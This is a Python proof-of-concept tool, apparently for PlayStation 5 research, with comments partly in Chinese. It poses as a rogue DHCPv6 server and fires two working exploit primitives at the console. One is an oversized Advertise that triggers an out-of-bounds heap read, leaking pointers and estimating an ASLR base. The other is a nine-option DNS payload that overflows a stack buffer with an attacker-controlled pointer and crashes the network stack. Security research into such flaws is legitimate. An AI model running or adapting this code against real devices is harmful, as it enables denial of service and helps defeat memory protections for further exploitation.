#!/usr/bin/env python3
"""
PS5 DHCPv6 漏洞检测器 — 与固件版本无关

测试s whether the two core vulnerabilities exist on a target PS5,
without requiring any firmware-specific offsets.

测试 1: OOB Read (ASLR leak)
  Sends a 2044-byte oversized Advertise. If the PS5's Request contains
  non-zero data in the IA_ADDR lifetime fields, the OOB read exists and
  heap metadata is leaking.

测试 2: DNS Stack Overflow
  Sends 9 DNS server options in an Advertise. If the PS5 crashes within
  ~15 seconds, the stack buffer overflow is confirmed. The overflow
  writes an attacker-controlled pointer to a stack variable used as an
  argument to FreeChunk, which crashes on the bogus address.

Both tests use only standard DHCPv6 protocol 消息s. No offsets,
未 绕过 ASLR, 未 code execution — just vulnerability confirmation.

Supports Linux, macOS and Windows on any interface / subnet, with or without
a router. See README.md for details.
"""

import argparse
import socket
import struct
import sys
import time

import netenv
from netenv import (
    IS_WINDOWS, IS_MACOS, IS_LINUX,
    DHCP6_SOLICIT, DHCP6_ADVERTISE, DHCP6_REQUEST, DHCP6_REPLY,
    DHCP6_RELAY_FORW, DHCP6_RELAY_REPL,
    OPT_CLIENTID, OPT_SERVERID, OPT_IA_NA, OPT_IA_ADDR, OPT_STATUS,
    OPT_DNS_SERVERS, DHCP6_CLIENT_PORT, DHCP6_SERVER_PORT, MSG_NAMES,
    dhcp6_option, dhcp6_msg, server_duid, parse_dhcp6, extract_iaid,
    resolve_interface, get_interface_ipv6, get_mac_address,
    create_socket, send_ra, send_pkt, wait_msg, ping_alive,
    add_common_args, init_from_args, discover_target_ip, get_target_ip,
)


# ─── 测试 1: OOB Read ────────────────────────────────────────────

def craft_oob_advertise(txid, cid, iaid):
    """2044-byte Advertise that reads past the IA_NA option boundary."""
    cid_opt = dhcp6_option(OPT_CLIENTID, cid)
    sid_opt = dhcp6_option(OPT_SERVERID, server_duid())
    non_pad = 4 + len(cid_opt) + len(sid_opt) + 4 + 4 + 8 + 4 + 4 + 8
    pad_data = max(2044 - non_pad, 0)
    ia_data = iaid + struct.pack('>II', 3600, 5400)
    ia_data += struct.pack('>HH', 0xFFFF, pad_data) + b'\x00' * pad_data
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\xb8\x00\x00\x00\x00'
    return dhcp6_msg(DHCP6_ADVERTISE, txid,
                     cid_opt + sid_opt + dhcp6_option(OPT_IA_NA, ia_data))


def extract_ia_addr(opts):
    ia = opts.get(OPT_IA_NA, b'')
    pos = 12
    while pos + 4 <= len(ia):
        st = struct.unpack('>H', ia[pos:pos+2])[0]
        sl = struct.unpack('>H', ia[pos+2:pos+4])[0]
        if st == OPT_IA_ADDR and sl >= 24:
            return (ia[pos+4:pos+20],
                    struct.unpack('>I', ia[pos+20:pos+24])[0],
                    struct.unpack('>I', ia[pos+24:pos+28])[0])
        pos += 4 + sl
    return None, 0, 0


def test_oob(sock, ifidx, target_ip, do_arp_scan=False):
    """测试越界读取漏洞。"""
    print('=' * 64)
    print('  测试 1：越界读取（堆元数据泄露）')
    print('  发送 2044 字节 Advertise，检查 Request 中是否含泄露数据')
    print('=' * 64)

    send_ra()
    print('\n>>> 在 PS5 上触发「测试互联网连接」 <<<\n')

    leaks = []
    for attempt in range(5):
        print(f'[{attempt+1}] 等待 Solicit...')
        _, txid, opts, src = wait_msg(sock, [DHCP6_SOLICIT],
                                       timeout=60 if attempt == 0 else 20,
                                       do_arp_scan=do_arp_scan)
        if not txid:
            send_ra()
            continue

        cid = opts.get(OPT_CLIENTID, b'')
        iaid = extract_iaid(opts.get(OPT_IA_NA, b''))

        pkt = craft_oob_advertise(txid, cid, iaid)
        print(f'    发送 OOB Advertise（{len(pkt)} 字节）')
        send_pkt(sock, pkt, src, ifidx)

        _, rt, ro, rs = wait_msg(sock, [DHCP6_REQUEST], timeout=8)
        if not rt:
            print('    未收到 Request')
            continue

        addr, pref, valid = extract_ia_addr(ro)
        if addr is None:
            print('    Request 中没有 IA_ADDR')
            continue

        addr_hex = addr.hex()
        leak_bytes = addr[12:16] + struct.pack('>I', pref) + struct.pack('>I', valid)

        print(f'    IA_ADDR：{addr_hex}')
        print(f'    首选生存时间：0x{pref:08x}')
        print(f'    有效生存时间：    0x{valid:08x}')
        print(f'    泄露字节：{leak_bytes.hex()}')

        if any(b != 0 for b in leak_bytes):
            fd_lo = struct.unpack('<I', addr[12:16])[0]
            fd_hi = struct.unpack('<I', struct.pack('>I', pref))[0]
            fd = (fd_hi << 32) | fd_lo
            bk_lo = struct.unpack('<I', struct.pack('>I', valid))[0]
            bk = (fd_hi << 32) | bk_lo

            print(f'\n    *** 泄露了非零数据 ***')
            print(f'    重建的 fd 指针：0x{fd:016x}')
            print(f'    重建的 bk 指针：0x{bk:016x}')

            if 0x800000000 <= fd <= 0x900000000:
                print(f'    fd 位于 ASLR 范围 —— 很可能是堆元数据！')
            if 0x800000000 <= bk <= 0x900000000:
                print(f'    bk 位于 ASLR 范围 —— 很可能是堆元数据！')

            leaks.append({'fd': fd, 'bk': bk, 'raw': leak_bytes})
        else:
            print(f'    泄露字节全为零（缓冲区可能较新）')
            leaks.append({'fd': 0, 'bk': 0, 'raw': leak_bytes})

        reply = craft_short_reply(rt, ro.get(OPT_CLIENTID, b''),
                                  extract_iaid(ro.get(OPT_IA_NA, b'')))
        send_pkt(sock, reply, rs, ifidx)
        break

    print(f'\n{"=" * 64}')
    if leaks and any(l['fd'] != 0 or l['bk'] != 0 for l in leaks):
        print('  结果：已确认越界读取')
        print('  堆元数据正通过 DHCPv6 IA_ADDR 字段泄露。')
        print('  结合固件特定的偏移表即可绕过 ASLR。')
        nonzero = [l for l in leaks if l['fd'] != 0]
        if nonzero:
            l = nonzero[0]
            for align in [0x4000, 0x1000]:
                for buf_hdr_guess in range(0x40000, 0x70000, align):
                    n = l['bk'] - buf_hdr_guess
                    if n % align == 0 and 0x800000000 <= n <= 0x900000000:
                        fd_off = l['fd'] - n
                        if 0x30000 <= fd_off <= 0x70000:
                            print(f'  候选值：N=0x{n:x}'
                                  f'（buf_hdr=0x{buf_hdr_guess:x})')
                            break
    elif leaks:
        print('  结果：不确定')
        print('  泄露字节全为零。可能需要堆喷射')
        print('  或多次尝试以获得非零残留数据。')
    else:
        print('  结果：未观察到泄露')
        print('  OOB Advertise 可能被拒绝，或 PS5')
        print('  固件已修补此漏洞。')
    print('=' * 64)
    return len(leaks) > 0


def craft_short_reply(txid, cid, iaid, lifetime=3):
    ia_data = iaid + struct.pack('>II', 1, 2)
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\xb8' + b'\x00' * 12 + b'\x00\x00\x00\x01'
    ia_data += struct.pack('>II', max(lifetime - 1, 1), lifetime)
    opts = dhcp6_option(OPT_CLIENTID, cid)
    opts += dhcp6_option(OPT_SERVERID, server_duid())
    opts += dhcp6_option(OPT_IA_NA, ia_data)
    opts += dhcp6_option(OPT_STATUS, struct.pack('>H', 0))
    return dhcp6_msg(DHCP6_REPLY, txid, opts)


# ─── 测试 2：DNS 栈溢出 ───────────────────────────────────

def craft_overflow_advertise(txid, cid, iaid):
    """Advertise with 9 DNS server options that overflow the stack buffer.

    Uses a recognizable crash pointer (0x4141414142424242) so the crash
    is clearly attributable to the overflow, not random corruption.
    """
    cid_opt = dhcp6_option(OPT_CLIENTID, cid)
    sid_opt = dhcp6_option(OPT_SERVERID, server_duid())

    ia_data = iaid + struct.pack('>II', 3600, 5400)
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\x20' + b'\x00' * 12 + b'\x00\x00\x00\x01'
    ia_data += struct.pack('>II', 300, 600)
    opt_ia = dhcp6_option(OPT_IA_NA, ia_data)
    opt_st = dhcp6_option(OPT_STATUS, struct.pack('>H', 0))

    CRASH_PTR = 0x4141414142424242
    dns_opts = b''
    for i in range(9):
        if i < 8:
            s1 = (b'\x20\x01\x0d\x20' + struct.pack('>H', i + 1) +
                  b'\x00' * 8 + b'\x00\x01')
            s2 = b'\x00' * 16
        else:
            s1 = (b'\x20\x01\x0d\xb8' + struct.pack('>H', 9) +
                  b'\x00' * 8 + b'\x00\x01')
            lo = CRASH_PTR & 0xFFFFFFFF
            hi = (CRASH_PTR >> 32) & 0xFFFFFFFF
            s2 = struct.pack('>II', lo, hi) + b'\x00' * 8
        dns_opts += dhcp6_option(OPT_DNS_SERVERS, s1 + s2)

    opts = cid_opt + sid_opt + opt_ia + opt_st + dns_opts
    return dhcp6_msg(DHCP6_ADVERTISE, txid, opts)


def test_overflow(sock, ifidx, target_ip, do_arp_scan=False):
    """测试 DNS 栈溢出漏洞。"""
    print('=' * 64)
    print('  测试 2：DNS 服务器地址栈缓冲区溢出')
    print('  发送 9 个 DNS 选项，监控是否崩溃（约 15 秒）')
    print('  注意：若漏洞存在，此操作将导致 PS5 网络协议栈崩溃')
    print('=' * 64)

    send_ra()
    print('\n>>> 在 PS5 上触发「测试互联网连接」 <<<\n')

    for attempt in range(5):
        print(f'[{attempt+1}] 等待 Solicit...')
        _, txid, opts, src = wait_msg(sock, [DHCP6_SOLICIT],
                                       timeout=60 if attempt == 0 else 20,
                                       do_arp_scan=do_arp_scan)
        if not txid:
            send_ra()
            continue

        cid = opts.get(OPT_CLIENTID, b'')
        iaid = extract_iaid(opts.get(OPT_IA_NA, b''))
        target_ip = get_target_ip() or target_ip

        pkt = craft_overflow_advertise(txid, cid, iaid)
        print(f'    发送溢出 Advertise ({len(pkt)} 字节，9 个 DNS 选项）')
        print(f'    崩溃指针：0x4141414142424242（MOVBE 编码）')
        send_pkt(sock, pkt, src, ifidx)

        print(f'    监控系统稳定性...')
        crashed = False
        for t in range(1, 21):
            time.sleep(1)
            alive = ping_alive(target_ip, timeout=1)
            if t % 3 == 0 or not alive:
                status = '存活' if alive else '已宕机'
                print(f'    [{t:2d}s] ping={status}')
            if not alive:
                crashed = True
                print(f'    系统于约 {t}s')
                time.sleep(2)
                if not ping_alive(target_ip, timeout=3):
                    print(f'    已确认：系统已宕机')
                break

        print(f'\n{"=" * 64}')
        if crashed:
            print('  结果：已确认崩溃 —— DNS 栈溢出存在')
            print('  PS5 收到 9 个 DNS 服务器选项后崩溃。')
            print('  FreeChunk 曾以指针 0x4141414142424242 被调用，')
            print('  证实攻击者可控的栈数据会进入 free()。')
        else:
            print('  结果：未崩溃')
            print('  系统仍存活。可能原因：')
            print('  - 固件已修补 DNS 选项缓冲区溢出')
            print('  - 崩溃指针落在已映射内存（可能性低）')
            print('  - 该固件版本的溢出位置不同')
        print('=' * 64)
        return crashed

    print('  未收到 Solicit')
    return False


# ─── 主程序 ─────────────────────────────────────────────────────────

def main():
    if not any(a in ('-h', '--help') for a in sys.argv[1:]):
        try:
            import netenv
            _st = netenv.ensure_admin()
        except Exception:
            _st = True
        if _st is None:
            return 0
        if _st is False:
            print('  ! 需要管理员或 ROOT 权限才能发送原始 ICMPv6 报文：'
                  'Windows 请右键「以管理员身份运行」（UAC 弹窗点「是」），'
                  'Linux/macOS 请用 sudo / ROOT 身份运行。')
            return 1
    parser = argparse.ArgumentParser(
        description='PS5 DHCPv6 漏洞检测器（与固件版本无关）')
    add_common_args(parser)
    parser.add_argument('--test', choices=['oob', 'overflow', 'both'],
                        default='both',
                        help='要运行的测试项（默认 both）')
    args = parser.parse_args()

    if init_from_args(args, verbose=False):
        return 0

    plat = 'Windows' if IS_WINDOWS else ('macOS' if IS_MACOS else 'Linux')
    print()
    print('  PS5 DHCPv6 漏洞检测器')
    print(f'  平台：{plat}')
    print(f'  目标：{get_target_ip() or "自动（从 Solicit 学习）"}')
    print()

    if IS_WINDOWS:
        print('  [*] RA 将使用原始 ICMPv6 套接字发送（需管理员权限，无需 Npcap / Scapy）')
        print()

    target_ip = get_target_ip()
    if target_ip and not ping_alive(target_ip):
        print(f'  [!] 无法 Ping 通 {target_ip} — PS5 是否已开机？')
        print(f'      仍将继续...\n')

    sock, ifidx = create_socket()

    if args.test in ('oob', 'both'):
        oob_result = test_oob(sock, ifidx, get_target_ip(),
                              do_arp_scan=args.arp_scan)
        if args.test == 'both' and oob_result:
            print('\n  OOB 测试完成。进行溢出测试前请重启 PS5。')
            print('  （溢出测试会导致网络协议栈崩溃。）\n')
            sock.close()
            input('  PS5 重启就绪后按回车...\n')
            sock, ifidx = create_socket()

    if args.test in ('overflow', 'both'):
        test_overflow(sock, ifidx, get_target_ip(),
                      do_arp_scan=args.arp_scan)

    sock.close()
    return 0


if __name__ == '__main__':
    sys.exit(main())
